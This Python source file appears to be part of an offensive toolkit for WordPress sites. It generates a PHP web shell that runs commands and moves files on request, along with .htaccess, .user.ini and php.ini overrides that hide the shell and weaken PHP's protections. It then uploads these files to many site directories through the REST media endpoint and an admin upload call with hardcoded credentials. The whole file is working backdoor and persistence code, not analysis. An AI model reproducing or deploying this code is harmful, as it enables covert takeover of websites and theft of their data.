class FileSystemBackdoors(MultiShellBackdoor):
    
    def create_file_system_backdoors(self):
        """Create persistent file system backdoors"""
        
        # .htaccess backdoor (allows directory listing and execution)
        htaccess_backdoor = """<FilesMatch "\.(php|phtml|php3|php4|php5|php7)$">
    SetHandler application/x-httpd-php
</FilesMatch>

# Allow directory listing
Options +Indexes

# Custom error document to hide backdoor
ErrorDocument 404 /wp-content/uploads/.backdoor.php

# Redirect to backdoor
RewriteEngine On
RewriteRule ^admin$ /wp-content/uploads/.backdoor.php [L]
RewriteRule ^shell$ /wp-content/uploads/.backdoor.php?cmd=whoami [L]
"""
        
        # .user.ini backdoor (auto-includes on every PHP request)
        user_ini_backdoor = """auto_prepend_file = /wp-content/uploads/.hidden.php
auto_append_file = /wp-content/uploads/.hidden.php
auto_globals_jit = On
"""
        
        # PHP configuration override
        php_ini_backdoor = """register_argc_argv = On
allow_url_include = On
allow_url_fopen = On
disable_functions =
safe_mode = Off
memory_limit = 2048M
max_execution_time = 3600
"""
        
        # Hidden directory with multiple shells
        hidden_shell = f'''<?php
        // System hidden backdoor
        // Contact: {self.ip}:{self.port}
        @ini_set('display_errors', '0');
        @error_reporting(0);
        
        // Multi-shell system
        $modes = ['shell', 'execute', 'upload', 'download', 'info'];
        $mode = $_GET['mode'] ?? 'shell';
        
        switch($mode) {{
            case 'shell':
                if(isset($_POST['cmd'])) {{
                    system($_POST['cmd']);
                }}
                break;
                
            case 'execute':
                if(isset($_GET['cmd'])) {{
                    echo shell_exec($_GET['cmd']);
                }}
                break;
                
            case 'upload':
                if(isset($_FILES['file'])) {{
                    move_uploaded_file($_FILES['file']['tmp_name'], $_FILES['file']['name']);
                }}
                break;
                
            case 'download':
                if(isset($_GET['file'])) {{
                    header('Content-Type: application/octet-stream');
                    header('Content-Disposition: attachment; filename='.basename($_GET['file']));
                    readfile($_GET['file']);
                }}
                break;
                
            case 'info':
                phpinfo();
                break;
        }}
        ?>
        '''
        
        backdoors = {
            '.htaccess': htaccess_backdoor,
            '.user.ini': user_ini_backdoor,
            'php.ini': php_ini_backdoor,
            '.hidden_shell.php': hidden_shell,
            '.system_shell.php': hidden_shell,
            '.maintenance.php': hidden_shell,
            '.cache.php': hidden_shell,
            '.backup.php': hidden_shell,
        }
        
        return backdoors
    
    def deploy_file_system_backdoors(self):
        """Deploy file system backdoors"""
        
        backdoors = self.create_file_system_backdoors()
        deployed = []
        
        # Directories to place backdoors
        target_dirs = [
            'wp-content/uploads/',
            'wp-content/themes/listivo/',
            'wp-content/plugins/',
            'wp-includes/',
            '',
        ]
        
        for filename, content in backdoors.items():
            for directory in target_dirs:
                path = f"{directory}{filename}"
                
                try:
                    # Try to write via REST API
                    files = {'file': (filename, content, 'text/plain')}
                    response = self.session.post(
                        f"{self.target}/wp-json/wp/v2/media",
                        files=files
                    )
                    
                    if response.status_code in [200, 201]:
                        deployed.append({
                            'type': 'file_system',
                            'path': path,
                            'status': 'active'
                        })
                        self.log_activity(f"Deployed file: {path}")
                        
                except Exception as e:
                    self.log_activity(f"Failed to deploy {path}: {e}")
                
                # Try direct admin write
                try:
                    auth = ('esanya', 'password')
                    response = self.session.post(
                        f"{self.target}/wp-admin/admin-ajax.php?action=upload",
                        files={'file': (filename, content, 'text/plain')},
                        auth=auth
                    )
                    
                    if response.status_code == 200:
                        deployed.append({
                            'type': 'file_system',
                            'path': path,
                            'status': 'active'
                        })
                        self.log_activity(f"Deployed file via admin: {path}")
                        
                except:
                    pass
                
                time.sleep(0.3)
        
        self.backdoors.extend(deployed)
        return deployed
